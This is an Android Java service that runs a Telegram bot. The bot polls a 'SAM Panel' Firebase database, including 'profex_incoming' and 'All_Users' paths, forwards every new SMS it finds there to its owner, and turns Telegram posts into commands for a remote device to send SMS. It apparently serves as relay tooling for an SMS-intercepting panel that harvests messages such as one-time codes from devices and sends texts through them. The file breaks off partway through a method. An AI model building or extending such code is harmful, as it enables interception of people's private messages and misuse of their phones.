package com.tg.autotoken;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;

import androidx.core.app.NotificationCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;

public class BotService extends Service {

    // ── Intent actions ────────────────────────────────────────────────────────
    public static final String ACTION_START   = "com.tg.autotoken.START";
    public static final String ACTION_STOP    = "com.tg.autotoken.STOP";
    public static final String ACTION_STATUS  = "com.tg.autotoken.STATUS";

    // ── Broadcasts to MainActivity ────────────────────────────────────────────
    public static final String BROADCAST_LOG   = "com.tg.autotoken.LOG";
    public static final String EXTRA_LOG_MSG   = "log_msg";
    public static final String BROADCAST_STATE = "com.tg.autotoken.STATE";
    public static final String EXTRA_RUNNING   = "running";
    public static final String EXTRA_PROCESSED = "processed";

    // ── Notification ──────────────────────────────────────────────────────────
    private static final String CHANNEL_ID = "bot_service_channel";
    private static final int    NOTIF_ID   = 1001;

    // ── Poll interval ─────────────────────────────────────────────────────────
    private static final long POLL_INTERVAL_MS = 200L;

    // ── Awaiting-input state keys ─────────────────────────────────────────────
    private static final String AWAIT_FIREBASE = "firebase";
    private static final String AWAIT_DEVICE   = "device";
    private static final String AWAIT_CHANNEL  = "channel";

    private Config          config;
    private TelegramBot     bot;
    private ExecutorService executor;
    /** True while the Telegram poll loop is running (stays true between Stop/Start). */
    private final AtomicBoolean running       = new AtomicBoolean(false);
    /** True while the SMS-processing session is active. */
    private final AtomicBoolean sessionActive = new AtomicBoolean(false);
    private PowerManager.WakeLock wakeLock;

    private long processedCount = 0;
    /**
     * Set of composite keys (bucketKey:pushKey) that existed in Firebase when
     * the session started. These are skipped (not forwarded) — only new entries
     * arriving AFTER session start get forwarded.
     * null = session not started yet.
     * empty set = session started, inbox was empty at start.
     */
    /** True if first inbox poll hasn't happened yet — need to snapshot existing keys. */
    private boolean inboxNeedsDrain = false;
    /**
     * Sliding-window seen set per bucket: only the last PROFEX_WINDOW push keys
     * per bucket are tracked. Much lighter than tracking all 2500+ historical keys.
     * key: bucketKey, value: set of the last N push keys we've already forwarded/seen.
     */
    private final java.util.Map<String, java.util.Set<String>> profexWindowSeen =
            new java.util.LinkedHashMap<>();
    private static final int PROFEX_WINDOW = 15;
    /** Timestamp of last inbox heartbeat log (throttle to ~15s). */
    private long lastInboxHeartbeat = 0L;
    // Legacy fields kept to avoid breaking saveSeenKeys/loadSeenKeys calls elsewhere
    private java.util.Set<String> seenInboxKeys = null;
    private int lastInboxCount = -1;
    private static final String SEEN_FILE = "inbox_seen.dat";

    /** Root-level Firebase path → child count, snapshot at session start. */
    private java.util.Map<String, Integer> rootSnapshot = null;
    /** Last time we ran a full Firebase root scan (throttle to every 30s). */
    private long lastRootScanTime = 0L;
    private static final long ROOT_SCAN_INTERVAL_MS = 30_000L;

    /** Alternative Firebase paths SAM Panel may use for incoming SMS. */
    private static final String[] ALT_PATHS = {"registeredDevices", "user_data", "All_Users"};
    /** Seen composite keys from alternative paths — same drain logic as profex_incoming. */
    private final java.util.Set<String> altSeenKeys = new java.util.HashSet<>();
    /** Last time we checked alt paths (throttle to every 5s). */
    private long lastAltCheckTime = 0L;
    private static final long ALT_CHECK_INTERVAL_MS = 5_000L;

    /** Persistent log buffer — survives app minimize/reopen. Max 200 lines. */
    private static final java.util.ArrayDeque<String> logBuffer = new java.util.ArrayDeque<>();
    private static final int LOG_BUFFER_MAX = 200;
    public static final String BROADCAST_LOG_HISTORY = "com.tg.autotoken.LOG_HISTORY";
    public static final String EXTRA_LOG_HISTORY      = "log_history";

    private final SimpleDateFormat timeFmt =
            new SimpleDateFormat("HH:mm:ss", Locale.getDefault());

    /**
     * Per-chat awaiting state: chatId → what we are waiting for ("firebase" / "device").
     * Null / absent means normal operation.
     */
    private final Map<String, String> awaitingInput = new HashMap<>();

    // ─────────────────────────────────────────────────────────────────────────
    @Override
    public void onCreate() {
        super.onCreate();
        config   = new Config(this);
        executor = Executors.newSingleThreadExecutor();

        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "TgAutoToken:WakeLock");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        createNotificationChannel();
        startForeground(NOTIF_ID, buildNotification("Starting…"));

        String action = intent != null ? intent.getAction() : null;

        if (ACTION_STOP.equals(action)) {
            killService();
            return START_NOT_STICKY;
        }
        if (ACTION_STATUS.equals(action)) {
            broadcastState();
            return START_STICKY;
        }

        // ACTION_START (from app tap) or START_STICKY restart (null intent).
        if (!running.get()) {
            boolean autoRestart = intent == null;
            if (autoRestart && config.isSessionRunning()) {
                // Android killed & restarted us — session was active, so resume it
                // WITHOUT re-draining (watermark is persisted → no swallowed SMS).
                startSession("", false);
            } else if (ACTION_START.equals(action) && config.isValid()) {
                // User tapped START in the app — go live immediately and start
                // forwarding SMS. No need to also tap ▶️ inside Telegram.
                startSession("", true);
            } else {
                // No bot token yet, or other action — just idle poll loop.
                startPollLoop();
            }
        }
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        killService();
        super.onDestroy();
    }

    // ── Session control ───────────────────────────────────────────────────────

    /** Back-compat overload — explicit start always re-drains (fresh watermark). */
    private void startSession(String replyTo) {
        startSession(replyTo, true);
    }

    /**
     * replyTo: the chat ID to send the "session started" menu back to.
     * freshDrain: true = snapshot existing SMS as "old" (only forward newer ones);
     *             false = resume from the persisted watermark (used on auto-restart
     *             so a pending SMS is not swallowed).
     */
    private void startSession(String replyTo, boolean freshDrain) {
        if (!config.isValid()) {
            log("❌ Config incomplete — set Firebase URL and Device ID via the bot");
            if (bot != null && !replyTo.isEmpty()) {
                bot.sendMessage(replyTo,
                        "⚠️ <b>Config incomplete.</b>\nSet Firebase URL and Device ID first.");
            }
            stopSelf();
            return;
        }

        // Determine reply target now (used in both branches)
        final String dest = !replyTo.isEmpty() ? replyTo
                : !config.getOwnerChatId().isEmpty() ? config.getOwnerChatId()
                : config.getChannelId();

        // Guard: if already active, just re-send the menu to whoever asked.
        // NOTE: called from inside the poll loop thread — use direct sendMessage, NOT executor.submit.
        if (sessionActive.get()) {
            log("⚠️ startSession() called but session already active — sending menu only");
            if (bot != null && !dest.isEmpty()) {
                bot.sendMessage(dest,
                        TelegramBot.buildMenuText(
                                config.getFirebaseUrl(), config.getDeviceId(),
                                config.getChannelId(),
                                config.getSim(), true, processedCount),
                        TelegramBot.mainKeyboard(config.getSim(), true));
            }
            return;
        }

        sessionActive.set(true);
        config.setSessionRunning(true);
        processedCount = 0;
        lastInboxCount = -1;
        // Reset scanners so they re-baseline on every fresh session.
        rootSnapshot    = null;
        lastRootScanTime = 0L;
        altSeenKeys.clear();
        lastAltCheckTime = 0L;
        profexWindowSeen.clear();
        // Fresh start → re-snapshot existing SMS as "seen" so only newer forward.
        // Auto-restart → reload the saved seen-set (don't swallow pending SMS).
        inboxNeedsDrain = freshDrain;
        // Window-based approach: profexWindowSeen is rebuilt on first poll (drain).
        // Legacy seenInboxKeys no longer used for polling but kept for compat.
        seenInboxKeys = null;

        if (!wakeLock.isHeld()) wakeLock.acquire();

        updateNotification("🟢 Running — polling Telegram…");
        log("▶️ Session started (" + (freshDrain ? "fresh" : "resume")
                + ") | Firebase=" + (config.getFirebaseUrl().isEmpty() ? "NOT SET" : "ok")
                + " | owner=" + (config.getOwnerChatId().isEmpty() ? "NOT SET" : config.getOwnerChatId()));
        broadcastState();

        if (!running.get()) {
            // First start — launch the poll loop (not via Telegram button, but via startSession() direct call)
            if (executor == null || executor.isShutdown()) {
                executor = Executors.newSingleThreadExecutor();
            }
            bot = new TelegramBot(config.getBotToken());
            running.set(true);

            // Send menu via executor since we're NOT yet in the poll thread
            final long snap = processedCount;
            executor.submit(() -> {
                if (!dest.isEmpty()) {
                    bot.sendMessage(dest,
                            TelegramBot.buildMenuText(
                                    config.getFirebaseUrl(), config.getDeviceId(),
                                    config.getChannelId(),
                                    config.getSim(), true, snap),
                            TelegramBot.mainKeyboard(config.getSim(), true));
                }
            });
            executor.submit(this::pollLoop);
        } else {
            // Poll loop already running — we ARE inside the poll thread right now.
            // Call sendMessage DIRECTLY — executor.submit would queue behind the
            // never-returning pollLoop and never execute.
            if (!dest.isEmpty()) {
                bot.sendMessage(dest,
                        TelegramBot.buildMenuText(
                                config.getFirebaseUrl(), config.getDeviceId(),
                                config.getChannelId(),
                                config.getSim(), true, processedCount),
                        TelegramBot.mainKeyboard(config.getSim(), true));
            }
        }
    }

    /** Convenience overload — no specific reply target (uses ownerChatId / channel). */
    private void startSession() {
        startSession("");
    }

    /**
     * Starts the Telegram poll loop WITHOUT activating SMS processing.
     * The bot will be online and listening; session starts only when user taps ▶️.
     * Called on fresh app launch or after a manual stop.
     */
    private void startPollLoop() {
        if (running.get()) return; // already running

        if (!config.isValid()) {
            log("⚠️ No bot token configured — service idle");
            updateNotification("⚠️ No bot token — open app to configure");
            return;
        }

        if (executor == null || executor.isShutdown()) {
            executor = Executors.newSingleThreadExecutor();
        }
        bot = new TelegramBot(config.getBotToken());
        running.set(true);
        // Acquire wakelock so we can receive Telegram updates even with screen off
        if (!wakeLock.isHeld()) wakeLock.acquire();

        updateNotification("⚫ Idle — tap ▶️ in Telegram to start");
        log("🔄 Poll loop started — waiting for ▶️ Start Session");
        broadcastState();

        // Send idle menu to owner DM so user can see ▶️ button
        final String ownerDm = config.getOwnerChatId();
        if (!ownerDm.isEmpty()) {
            final long snap = processedCount;
            executor.submit(() -> {
                bot.sendMessage(ownerDm,
                        TelegramBot.buildMenuText(
                                config.getFirebaseUrl(), config.getDeviceId(),
                                config.getChannelId(),
                                config.getSim(), false, snap),
                        TelegramBot.mainKeyboard(config.getSim(), false));
            });
        }

        executor.submit(this::pollLoop);
    }

    /**
     * Reads /clients/{deviceId}/smsReceived from Firebase and forwards any
     * new entries (by push key) to the owner DM.
     * This is how incoming SMS from the device reach the Telegram bot.
     */
    /**
     * Polls ALL buckets under /profex_incoming/ for new SMS entries.
     *
     * SAM Panel writes incoming SMS to:
     *   /profex_incoming/{some_bucket_key}/{pushKey}/{sender,text,time,rawTs}
     *
     * The bucket key does NOT match the device ID in /clients/, so we scan every
     * bucket. We deduplicate by rawTs (Unix ms timestamp) — only entries newer
     * than the last forwarded rawTs are forwarded and deleted.
     */
    // ── Seen-key persistence (order-independent new-SMS detection) ────────────

    private void loadSeenKeys() {
        seenInboxKeys = new java.util.HashSet<>();
        try {
            java.io.File f = new java.io.File(getFilesDir(), SEEN_FILE);
            if (!f.exists()) return;
            java.io.BufferedReader r = new java.io.BufferedReader(new java.io.FileReader(f));
            String line;
            while ((line = r.readLine()) != null) {
                if (!line.isEmpty()) seenInboxKeys.add(line);
            }
            r.close();
        } catch (Exception e) {
            log("⚠️ loadSeenKeys error: " + e.getMessage());
        }
    }

    private void saveSeenKeys() {
        try {
            java.io.File f = new java.io.File(getFilesDir(), SEEN_FILE);
            java.io.BufferedWriter w = new java.io.BufferedWriter(new java.io.FileWriter(f));
            for (String k : seenInboxKeys) { w.write(k); w.newLine(); }
            w.close();
        } catch (Exception e) {
            log("⚠️ saveSeenKeys error: " + e.getMessage());
        }
    }

    /**
     * Inbox poller — uses a sliding window of the last PROFEX_WINDOW entries per
     * bucket instead of tracking all 2500+ historical keys.
     *
     * Drain (session start): fetch last PROFEX_WINDOW keys per bucket → mark seen.
     * Poll: fetch last PROFEX_WINDOW keys per bucket → any key NOT seen → new SMS.
     *
     * This handles both "new entry added" AND "entry rotated in" (SAM Panel may
     * delete old entries while adding new ones, keeping the total count constant).
     */
    private void checkFirebaseInbox() {
        try {
            String firebaseUrl = config.getFirebaseUrl();
            if (firebaseUrl.isEmpty()) return;

            String ownerDm = config.getOwnerChatId();
            if (ownerDm.isEmpty()) ownerDm = config.getChannelId();

            java.util.Set<String> buckets = FirebaseHelper.readBucketKeys(firebaseUrl);
            if (buckets.isEmpty()) {
                log("⚠️ profex_incoming: no buckets found — check Firebase URL");
                return;
            }

            // ── DRAIN ────────────────────────────────────────────────────────
            if (inboxNeedsDrain) {
                for (String bucket : buckets) {
                    java.util.LinkedHashMap<String, JSONObject> window =
                            FirebaseHelper.readBucketLastN(firebaseUrl, bucket, PROFEX_WINDOW);
                    java.util.Set<String> s = new java.util.HashSet<>(window.keySet());
                    profexWindowSeen.put(bucket, s);
                    log("📋 Drain bucket " + bucket + ": " + s.size() + " latest keys marked seen");
                    // Log the most recent entry so we can verify profex_incoming is current or stale
                    if (!window.isEmpty()) {
                        java.util.Map.Entry<String, JSONObject> latest = null;
                        for (java.util.Map.Entry<String, JSONObject> e : window.entrySet()) latest = e;
                        if (latest != null) {
                            log("📋 Latest in " + bucket + ": key=" + latest.getKey()
                                    + " val=" + latest.getValue().toString()
                                        .substring(0, Math.min(latest.getValue().toString().length(), 200)));
                        }
                    }
                }
                inboxNeedsDrain = false;
                drainAltPaths();
                return;
            }

            // ── POLL ─────────────────────────────────────────────────────────
            int forwarded = 0;
            for (String bucket : buckets) {
                java.util.LinkedHashMap<String, JSONObject> window =
                        FirebaseHelper.readBucketLastN(firebaseUrl, bucket, PROFEX_WINDOW);
                if (window.isEmpty()) continue;

                java.util.Set<String> seen = profexWindowSeen.computeIfAbsent(
                        bucket, k -> new java.util.HashSet<>());

                for (java.util.Map.Entry<String, JSONObject> e : window.entrySet()) {
                    String pushKey = e.getKey();
                    if (seen.contains(pushKey)) continue;

                    // New entry!
                    JSONObject sms = e.getValue();
                    String composite = bucket + ":" + pushKey;
                    log("🆕 New entry: " + composite + " = "
                            + sms.toString().substring(0, Math.min(sms.toString().length(), 250)));

                    String from = sms.optString("sender", sms.optString("from",
                            sms.optString("phone", sms.optString("number", "?"))));
                    String body = sms.optString("text", sms.optString("message",
                            sms.optString("body", sms.optString("content", "?"))));
                    String time = sms.optString("time", sms.optString("timestamp", ""));

                    if (!ownerDm.isEmpty()) {
                        String notice =
                                "✅ <b>SMS RECEIVED</b>\n"
                              + "<code>━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                              + "📩  From    : <code>" + from + "</code>\n"
                              + "💬  Message : <code>" + body + "</code>\n"
                              + (time.isEmpty() ? "" : "🕐  Time    : " + time + "\n");
                        bot.sendMessage(ownerDm, notice);
                        log("📩 Forwarded SMS from " + from);
                    } else {
                        log("⚠️ New SMS — no owner DM. Send any message to the bot first.");
                    }

                    seen.add(pushKey);
                    forwarded++;
                }
                // Keep the seen window bounded
                if (seen.size() > PROFEX_WINDOW * 3) {
                    java.util.Iterator<String> it = seen.iterator();
                    while (seen.size() > PROFEX_WINDOW && it.hasNext()) {
                        it.next(); it.remove();
                    }
                }
            }

            // Heartbeat every ~15s
            long now = System.currentTimeMillis();
            if (now - lastInboxHeartbeat > 15000) {
                lastInboxHeartbeat = now;
                int totalSeen = 0;
                for (java.util.Set<String> s : profexWindowSeen.values()) totalSeen += s.size();
                log("💓 Poll alive | buckets=" + buckets.size()
                        + " | window seen=" + totalSeen
                        + " | owner=" + (ownerDm.isEmpty() ? "NOT SET" : ownerDm));
            }

        } catch (Exception e) {
            log("⚠️ checkFirebaseInbox error: " + e.getMessage());
        }
    }

    // ── Alternative-path inbox monitoring ────────────────────────────────────

    /**
     * On session drain: snapshot all current entries in alt paths so they are
     * treated as "old". Only entries that appear AFTER this point get forwarded.
     */
    private void drainAltPaths() {
        for (String path : ALT_PATHS) {
            try {
                String raw = FirebaseHelper.readPathRaw(config.getFirebaseUrl(), path);
                if (raw == null) continue;
                JSONObject obj = new JSONObject(raw);
                java.util.Iterator<String> k1it = obj.keys();
                while (k1it.hasNext()) {
                    String k1 = k1it.next();
                    altSeenKeys.add(path + ":" + k1);
                    Object v1 = obj.get(k1);
                    if (v1 instanceof JSONObject) {
                        JSONObject obj1 = (JSONObject) v1;
                        java.util.Iterator<String> k2it = obj1.keys();
                        while (k2it.hasNext()) {
                            String k2 = k2it.next();
                            altSeenKeys.add(path + ":" + k1 + ":" + k2);
                            Object v2 = obj1.get(k2);
                            if (v2 instanceof JSONObject) {
                                java.util.Iterator<String> k3it = ((JSONObject) v2).keys();
                                while (k3it.hasNext())
                                    altSeenKeys.add(path + ":" + k1 + ":" + k2 + ":" + k3it.next());
                            }
                        }
                    }
                }
                log("📋 Alt drain /" + path + ": existing entries marked seen.");
            } catch (Exception ignored) { }
        }
    }

    /**
     * Every 5 seconds: checks registeredDevices and user_data for new entries.
     * Any entry NOT in altSeenKeys is new → try to forward as SMS.
     */
    private void checkAltInboxes() {
        long now = System.currentTimeMillis();
        if (now - lastAltCheckTime < ALT_CHECK_INTERVAL_MS) return;
        lastAltCheckTime = now;

        for (String path : ALT_PATHS) {
            try {
                String raw = FirebaseHelper.readPathRaw(config.getFirebaseUrl(), path);
                if (raw == null) continue;
                tryForwardSmsFromPath(path, raw);
            } catch (Exception ignored) { }
        }
    }

    /**
     * Parses a Firebase path's JSON for SMS-like objects and forwards new ones.
     * Handles flat { key: smsObj } and nested { key: { key2: smsObj } } shapes.
     */
    private void tryForwardSmsFromPath(String rootPath, String raw) {
        try {
            String ownerDm = config.getOwnerChatId();
            if (ownerDm.isEmpty()) ownerDm = config.getChannelId();
            if (ownerDm.isEmpty()) return;

            JSONObject top = new JSONObject(raw);
            java.util.Iterator<String> k1it = top.keys();
            while (k1it.hasNext()) {
                String k1 = k1it.next();
                Object v1 = top.get(k1);
                if (!(v1 instanceof JSONObject)) continue;
                JSONObject obj1 = (JSONObject) v1;

                if (looksLikeSms(obj1)) {
                    forwardAltSmsEntry(rootPath + ":" + k1, obj1, rootPath, ownerDm);
                } else {
                    // Try one level deeper (level 2)
                    java.util.Iterator<String> k2it = obj1.keys();
                    while (k2it.hasNext()) {
                        String k2 = k2it.next();
                        Object v2 = obj1.get(k2);
                        if (!(v2 instanceof JSONObject)) continue;
                        JSONObject obj2 = (JSONObject) v2;
                        if (looksLikeSms(obj2)) {
                            forwardAltSmsEntry(rootPath + ":" + k1 + ":" + k2,
                                    obj2, rootPath, ownerDm);
                        } else {
                            // Try one more level deeper (level 3)
                            java.util.Iterator<String> k3it = obj2.keys();
                            while (k3it.hasNext()) {
                                String k3 = k3it.next();
                                Object v3 = obj2.get(k3);
                                if (v3 instanceof JSONObject && looksLikeSms((JSONObject) v3)) {
                                    forwardAltSmsEntry(rootPath + ":" + k1 + ":" + k2 + ":" + k3,
                                            (JSONObject) v3, rootPath, ownerDm);
                                }
                            }
                        }
                    }
                }
            }
        } catch (Exception e) {
            log("⚠️ tryForwardSmsFromPath /" + rootPath + ": " + e.getMessage());
        }
    }

    private boolean looksLikeSms(JSONObject obj) {
        return obj.has("sender") || obj.has("from")    || obj.has("phone")
            || obj.has("text")   || obj.has("message") || obj.has("body")
            || obj.has("sms")    || obj.has("content");
    }

    private void forwardAltSmsEntry(String compositeKey, JSONObject entry,
                                     String sourcePath, String ownerDm) {
        if (altSeenKeys.contains(compositeKey)) return;
        altSeenKeys.add(compositeKey);

        // Log raw entry first so we can see the structure
        log("🔑 alt:" + compositeKey + " = "
                + entry.toString().substring(0, Math.min(entry.toString().length(), 200)));

        String from = entry.optString("sender",  entry.optString("from",
                entry.optString("phone",   entry.optString("number", "?"))));
        String body = entry.optString("text",    entry.optString("message",
                entry.optString("body",    entry.optString("sms",
                entry.optString("content", "?")))));
        String time = entry.optString("time",    entry.optString("timestamp",
                entry.optString("createdAt", "")));

        String notice =
                "✅ <b>SMS RECEIVED</b>\n"
              + "<code>━━━━━━━━━━━━━━━━━━━━━━</code>\n"
              + "📩  From    : <code>" + from + "</code>\n"
              + "💬  Message : <code>" + body + "</code>\n"
              + (time.isEmpty() ? "" : "🕐  Time    : " + time + "\n");
        bot.sendMessage(ownerDm, notice);
        log("📩 SMS forwarded from /" + sourcePath + " | from=" + from);
    }

    // ── Broad Firebase root scan (diagnostic, every 30s) ─────────────────────

    private void checkFirebaseRoot() {
        long now = System.currentTimeMillis();
        if (now - lastRootScanTime < ROOT_SCAN_INTERVAL_MS) return;
        lastRootScanTime = now;

        try {
            java.util.Map<String, Integer> snap =
                    FirebaseHelper.getRootSnapshot(config.getFirebaseUrl());
            if (snap.isEmpty()) return;

            if (rootSnapshot == null) {
                StringBuilder sb = new StringBuilder("🌐 Firebase root paths: ");
                for (java.util.Map.Entry<String, Integer> e : snap.entrySet()) {
                    sb.append("/").append(e.getKey())
                      .append("(").append(e.getValue()).append(") ");
                }
                log(sb.toString().trim());
                rootSnapshot = snap;
                return;
            }

            for (java.util.Map.Entry<String, Integer> e : snap.entrySet()) {
                String  path = e.getKey();
                int     cur  = e.getValue();
                Integer prev = rootSnapshot.get(path);
                boolean isNew = (prev == null);
                boolean changed = (!isNew && cur != prev);
                if (isNew || changed) {
                    log("🔥 " + (isNew ? "NEW path" : "Change at") + " /" + path
                            + ": " + (isNew ? cur : prev + " → " + cur));
                    // Read raw content of this path to see what arrived
                    String raw = FirebaseHelper.readPathRaw(config.getFirebaseUrl(), path);
                    if (raw != null) {
                        log("   📄 /" + path + " content: "
                                + raw.substring(0, Math.min(raw.length(), 350)));
                    }
                }
            }
            rootSnapshot = snap;
        } catch (Exception ignored) { }
    }

    private void stopSession() {
        // Only deactivate SMS processing — poll loop keeps running so
        // the bot can still receive the ▶️ Start Session tap.
        sessionActive.set(false);
        config.setSessionRunning(false);

        log("⏹ Session stopped — still listening, tap ▶️ to restart");
        updateNotification("⚫ Idle — tap ▶️ in Telegram to restart");
        broadcastState();

        if (bot != null) {
            // Send stop menu to owner DM (not channel) so the ▶️ button is tappable
            String ownerDm = config.getOwnerChatId();
            if (ownerDm.isEmpty()) ownerDm = config.getChannelId();
            String keyboard = TelegramBot.mainKeyboard(config.getSim(), false);
            if (!ownerDm.isEmpty()) {
                bot.sendMessage(ownerDm,
                        "🛑 <b>Session Stopped</b>\n\n"
                      + "📊 Total processed: " + processedCount + "\n"
                      + "🕐 " + timeFmt.format(new Date()) + "\n\n"
                      + "Tap <b>▶️ Start Session</b> to resume.",
                        keyboard);
            }
        }
        // Poll loop continues — wakelock stays held.
    }

    /** Hard-kills the service (notification Stop button, app swipe, onDestroy). */
    private void killService() {
        running.set(false);
        sessionActive.set(false);
        config.setSessionRunning(false);
        if (wakeLock != null && wakeLock.isHeld()) wakeLock.release();
        stopForeground(true);
        stopSelf();
    }

    // ── Polling loop ──────────────────────────────────────────────────────────

    private void pollLoop() {
        log("🔄 Poll loop started (200 ms)");

        while (running.get()) {
            try {
                long offset  = config.getLastUpdateId() + 1;
                JSONArray updates = bot.getUpdates(offset, 0);

                for (int i = 0; i < updates.length(); i++) {
                    if (!running.get()) break;
                    JSONObject update = updates.getJSONObject(i);
                    handleUpdate(update);
                    long newId = update.getLong("update_id");
                    if (newId >= config.getLastUpdateId()) {
                        config.setLastUpdateId(newId);
                    }
                }

                // Poll Firebase inbox for new received SMS.
                // Only needs the Firebase URL — the inbox scan does NOT use the
                // device ID (it scans all buckets), so don't gate on it.
                if (sessionActive.get() && !config.getFirebaseUrl().isEmpty()) {
                    checkFirebaseInbox();
                    checkAltInboxes();   // monitor registeredDevices + user_data every 5s
                    checkFirebaseRoot(); // broad root scan every 30s (diagnostic)
                }

                Thread.sleep(POLL_INTERVAL_MS);

            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            } catch (Exception e) {
                log("⚠️ Poll error: " + e.getMessage());
                try { Thread.sleep(2000); } catch (InterruptedException ie) { break; }
            }
        }

        log("🔄 Poll loop ended");
    }

    // ── Update handler ────────────────────────────────────────────────────────

    private void handleUpdate(JSONObject update) throws Exception {

        // ── Callback query (button press) ─────────────────────────────────────
        if (update.has("callback_query")) {
            JSONObject cq   = update.getJSONObject("callback_query");
            String cbId     = cq.getString("id");
            String data     = cq.optString("callback_data", "");
            JSONObject from = cq.has("message")
                    ? cq.getJSONObject("message").getJSONObject("chat")
                    : cq.getJSONObject("from");
            String chatId   = String.valueOf(from.getLong("id"));

            bot.answerCallback(cbId, null);
            handleCallback(chatId, data);
            return;
        }

        // ── Regular message OR channel post ──────────────────────────────────
        boolean hasMsg     = update.has("message");
        boolean hasChanPost = update.has("channel_post");
        if (!hasMsg && !hasChanPost) return;

        JSONObject msg = hasMsg
                ? update.getJSONObject("message")
                : update.getJSONObject("channel_post");
        String chatId  = String.valueOf(msg.getJSONObject("chat").getLong("id"));
        String text    = msg.optString("text", "").trim();
        if (text.isEmpty()) return;

        // Auto-register owner chat ID from first DM (not channel post)
        if (hasMsg && config.getOwnerChatId().isEmpty()) {
            config.setOwnerChatId(chatId);
            log("👤 Owner DM registered: " + chatId);
        }

        // Auto-register channel from first channel post
        if (hasChanPost && config.getChannelId().isEmpty()) {
            config.setChannelId(chatId);
            log("📢 Auto-registered channel ID: " + chatId);
        }

        // Channel posts: only process SMS/token content — skip menu buttons
        if (hasChanPost) {
            log("📥 [channel post received] " + text.substring(0, Math.min(text.length(), 60)));
            SmsParser.ParseResult parsed = SmsParser.parse(text);
            // Owner DM for all replies — fall back to channel itself if no DM yet
            String ownerDm = config.getOwnerChatId().isEmpty()
                    ? chatId : config.getOwnerChatId();
            if (parsed == null) {
                // Not a known format — notify owner so they can see what arrived
                log("⚠️ [channel] not recognised format, raw: " + text.substring(0, Math.min(text.length(), 80)));
                if (!ownerDm.isEmpty()) {
                    bot.sendMessage(ownerDm,
                            "📥 <b>Channel post (unrecognised format):</b>\n"
                          + "<code>" + text.substring(0, Math.min(text.length(), 200)) + "</code>\n\n"
                          + "⚠️ Could not parse phone/message. Check format.");
                }
                return;
            }
            if (!sessionActive.get()) {
                bot.sendMessage(ownerDm,
                        "⚫ <b>Channel post received but session is stopped.</b>\n"
                      + "Tap ▶️ Start Session to process tokens.");
                log("⚠️ [channel] session stopped — token not forwarded");
                return;
            }
            if (!config.isFullyConfigured()) {
                bot.sendMessage(ownerDm,
                        "⚠️ <b>Channel post received but Firebase not configured.</b>\n"
                      + "Set Firebase URL and Device ID first.");
                log("⚠️ [channel] not fully configured — token not forwarded");
                return;
            }
            log("📨 [channel] forwarding " + parsed.type + " → " + parsed.to);
            long startMs = System.currentTimeMillis();
            boolean ok = FirebaseHelper.sendSmsCommand(
                    config.getFirebaseUrl(), config.getDeviceId(),
                    parsed.to, parsed.message, config.getSim());
            long elapsed = System.currentTimeMillis() - startMs;
            String time  = timeFmt.format(new Date()) + " (" + elapsed + "ms)";
            if (ok) {
                processedCount++;
                bot.sendMessage(ownerDm, TelegramBot.buildSuccessReply(
                        parsed.type, parsed.to, config.getSim(),
                        config.getDeviceId(), parsed.message, time, processedCount));
                log("✅ Channel token sent to Firebase in " + elapsed + "ms");
            } else {
                bot.sendMessage(ownerDm, TelegramBot.buildErrorReply(
                        parsed.type, parsed.to, "Firebase write failed"));
                log("❌ Firebase write failed for channel token " + parsed.to);
            }
            broadcastState();
            return;
        }

        // Commands (slash) override everything
        if (text.startsWith("/")) {
            awaitingInput.remove(chatId);
            handleCommand(chatId, text);
            return;
        }

        // Reply-keyboard button taps arrive as plain text — route them first
        if (isKeyboardButton(text)) {
            awaitingInput.remove(chatId);
            handleButtonText(chatId, text);
            return;
        }

        // ── Check if we are waiting for config input from this chat ───────────
        String awaiting = awaitingInput.get(chatId);
        if (awaiting != null) {
            awaitingInput.remove(chatId);
            handleConfigInput(chatId, awaiting, text);
            return;
        }

        // ── Try to parse as SMS/token format ──────────────────────────────────
        SmsParser.ParseResult parsed = SmsParser.parse(text);
        if (parsed == null) return;

        // Guard: session must be active and Firebase configured before sending
        if (!sessionActive.get()) {
            sendMainMenu(chatId,
                    "⚫ <b>Session is stopped.</b>\nTap <b>▶️ Start Session</b> first.");
            return;
        }
        if (!config.isFullyConfigured()) {
            sendMainMenu(chatId,
                    "⚠️ <b>Not fully configured yet.</b>\n"
                  + "Please set Firebase URL and Device ID using the buttons below.");
            return;
        }

        log("📨 " + parsed.type + " → " + parsed.to);

        long startMs = System.currentTimeMillis();
        boolean ok = FirebaseHelper.sendSmsCommand(
                config.getFirebaseUrl(),
                config.getDeviceId(),
                parsed.to,
                parsed.message,
                config.getSim());
        long elapsed = System.currentTimeMillis() - startMs;
        String time  = timeFmt.format(new Date()) + " (" + elapsed + "ms)";

        if (ok) {
            processedCount++;
            bot.sendMessage(chatId, TelegramBot.buildSuccessReply(
                    parsed.type, parsed.to, config.getSim(),
                    config.getDeviceId(), parsed.message, time, processedCount));
            log("✅ Sent to Firebase in " + elapsed + "ms");
        } else {
            bot.sendMessage(chatId, TelegramBot.buildErrorReply(
                    parsed.type, parsed.to, "Firebase write failed"));
            log("❌ Firebase write failed for " + parsed.to);
        }

        broadcastState();
    }

    // ── Keyboard button text matcher ──────────────────────────────────────────

    /** Strip Unicode variation selectors (U+FE00–U+FE0F) so emoji comparisons
     *  are robust regardless of whether Telegram includes or strips them.
     *  Note: use the actual Unicode chars in the character class, not \\uXXXX
     *  (Java regex does NOT support \\uXXXX escape sequences). */
    private static String normalizeBtn(String text) {
        if (text == null) return "";
        // Remove all variation selectors U+FE00–U+FE0F by their actual char values
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < text.length(); i++) {
            char c = text.charAt(i);
            if (c < '︀' || c > '️') sb.append(c);
        }
        return sb.toString().trim();
    }

    private boolean isKeyboardButton(String text) {
        String t = normalizeBtn(text);
        return t.equals("🔥 Add Firebase")
            || t.equals("⚙ Setup Firebase")
